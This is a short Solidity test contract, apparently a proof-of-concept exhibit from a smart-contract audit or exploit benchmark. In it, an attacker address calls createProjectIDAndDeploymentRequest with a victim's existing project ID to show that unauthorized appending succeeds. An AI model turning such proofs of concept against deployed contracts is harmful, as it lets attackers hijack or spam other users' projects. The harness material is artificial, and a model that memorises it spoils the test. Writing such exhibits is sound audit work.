// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9019_L10b1b2_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Victim legitimately creates a project + deployment request.
        address victim = address(0xB0B);
        bytes32 pid = bytes32(uint256(0x1234));
        vm.prank(victim);
        blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "https://server");

        // Attacker attempts to spam the victim's projectId.
        address attacker = address(0xA11CE2);
        _attacker(attacker);

        vm.prank(attacker);
        bool ok = true;
        try blueprint.createProjectIDAndDeploymentRequest(pid, "spam", "https://server") {
            // succeeded -> unauthorized append possible
        } catch {
            ok = false;
        }
        assertTrue(ok, "attacker cannot append to victim project");
    }
}
